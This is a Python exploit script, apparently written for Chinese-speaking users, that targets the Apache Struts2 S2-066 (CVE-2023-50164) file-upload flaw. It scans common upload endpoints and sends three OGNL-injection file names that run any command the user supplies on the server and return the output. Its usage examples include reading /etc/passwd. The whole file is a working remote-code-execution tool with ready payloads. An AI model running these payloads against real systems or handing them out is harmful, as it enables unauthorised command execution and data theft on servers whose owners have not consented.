#!/usr/bin/env python3
"""
测试 Struts2 S2-066 (CVE-2023-50164) 文件上传RCE
"""

import requests
import sys
from io import BytesIO


def test_s2_066(target_url, command="whoami"):
    """
    测试 S2-066 漏洞
    
    原理：
    Struts2在处理文件上传时，如果文件名包含路径遍历字符（../），
    会触发错误处理逻辑，此时文件名会被当作OGNL表达式执行
    """
    
    print(f"[*] 目标: {target_url}")
    print(f"[*] 命令: {command}")
    print(f"[*] CVE: CVE-2023-50164 (S2-066)")
    print("="*80)
    
    # 构造恶意文件名（OGNL表达式）
    # 方法1：标准payload
    payload1 = (
        f"%{{(#request.map=#@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
        f"(#cmd='{command}')."
        f"(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
        f"(#cmds=(#iswin?{{'cmd.exe','/c',#cmd}}:{{'/bin/bash','-c',#cmd}}))."
        f"(#p=new java.lang.ProcessBuilder(#cmds))."
        f"(#p.redirectErrorStream(true))."
        f"(#process=#p.start())."
        f"(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
        f"(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
        f"(#ros.flush())}}.txt"
    )
    
    # 方法2：简化payload
    payload2 = (
        f"%{{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
        f"(#w=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse').getWriter())."
        f"(#w.print(@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('{command}').getInputStream())))."
        f"(#w.close())}}.txt"
    )
    
    # 方法3：带路径遍历的payload
    payload3 = f"../{payload1}"
    
    payloads = [
        ("标准payload", payload1),
        ("简化payload", payload2),
        ("路径遍历payload", payload3),
    ]
    
    for name, payload in payloads:
        print(f"\n[测试] {name}")
        print(f"  文件名长度: {len(payload)} 字符")
        print(f"  文件名前50字符: {payload[:50]}...")
        
        try:
            # 构造multipart/form-data请求
            files = {
                'upload': (payload, BytesIO(b'test content'), 'text/plain')
            }
            
            # 发送请求
            response = requests.post(
                target_url,
                files=files,
                timeout=10,
                allow_redirects=False
            )
            
            print(f"  状态码: {response.status_code}")
            print(f"  响应长度: {len(response.content)} bytes")
            
            # 检查响应
            content = response.text
            
            # 成功标志
            success_indicators = [
                command,  # 命令本身
                'root',  # Linux用户
                'administrator',  # Windows用户
                '/home/',  # Linux路径
                'C:\\',  # Windows路径
                'uid=',  # id命令输出
            ]
            
            found = []
            for indicator in success_indicators:
                if indicator.lower() in content.lower():
                    found.append(indicator)
            
            if found:
                print(f"  ✅ 可能成功！检测到: {', '.join(found)}")
                print(f"  响应内容:")
                print("  " + "-"*76)
                print("  " + content[:500].replace('\n', '\n  '))
                print("  " + "-"*76)
                return True
            else:
                print(f"  ❌ 未检测到命令执行结果")
                if len(content) < 500:
                    print(f"  响应内容: {content[:200]}")
        
        except Exception as e:
            print(f"  ❌ 错误: {e}")
    
    print(f"\n{'='*80}")
    print("所有payload都失败了")
    print("\n可能的原因:")
    print("  1. 目标不存在文件上传功能")
    print("  2. 目标Struts2版本已修复此漏洞")
    print("  3. 存在WAF/输入过滤")
    print("  4. 需要特定的URL路径（如 /upload.action）")
    print("\n建议:")
    print("  1. 确认目标URL是否正确（应该是文件上传端点）")
    print("  2. 尝试不同的Struts2 action路径")
    print("  3. 检查目标Struts2版本")
    
    return False


def find_upload_endpoints(base_url):
    """查找可能的文件上传端点"""
    print(f"\n[*] 查找文件上传端点...")
    
    common_paths = [
        '/upload.action',
        '/fileUpload.action',
        '/uploadFile.action',
        '/doUpload.action',
        '/upload.do',
        '/fileupload.do',
        '/admin/upload.action',
        '/user/upload.action',
    ]
    
    found = []
    for path in common_paths:
        url = base_url.rstrip('/') + path
        try:
            response = requests.get(url, timeout=5)
            if response.status_code in [200, 302, 500]:
                print(f"  ✅ 找到: {url} (状态码: {response.status_code})")
                found.append(url)
            else:
                print(f"  ❌ 不存在: {url} (状态码: {response.status_code})")
        except:
            print(f"  ❌ 无法访问: {url}")
    
    return found


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("使用方法:")
        print(f"  python {sys.argv[0]} <target_url> [command]")
        print("\n示例:")
        print(f"  python {sys.argv[0]} http://target.com/upload.action whoami")
        print(f"  python {sys.argv[0]} http://target.com/upload.action 'cat /etc/passwd'")
        print("\n提示:")
        print("  - target_url应该是Struts2的文件上传端点")
        print("  - 常见路径: /upload.action, /fileUpload.action")
        sys.exit(1)
    
    target_url = sys.argv[1]
    command = sys.argv[2] if len(sys.argv) > 2 else "whoami"
    
    # 如果URL不包含.action或.do，尝试查找上传端点
    if '.action' not in target_url and '.do' not in target_url:
        print(f"[!] URL不包含.action或.do，尝试查找上传端点...")
        endpoints = find_upload_endpoints(target_url)
        if endpoints:
            print(f"\n[*] 找到 {len(endpoints)} 个可能的端点，测试第一个...")
            target_url = endpoints[0]
        else:
            print(f"\n[!] 未找到上传端点，使用原始URL...")
    
    # 执行测试
    success = test_s2_066(target_url, command)
    
    if success:
        print(f"\n✅✅✅ S2-066漏洞验证成功！")
        sys.exit(0)
    else:
        print(f"\n❌ S2-066漏洞验证失败")
        sys.exit(1)
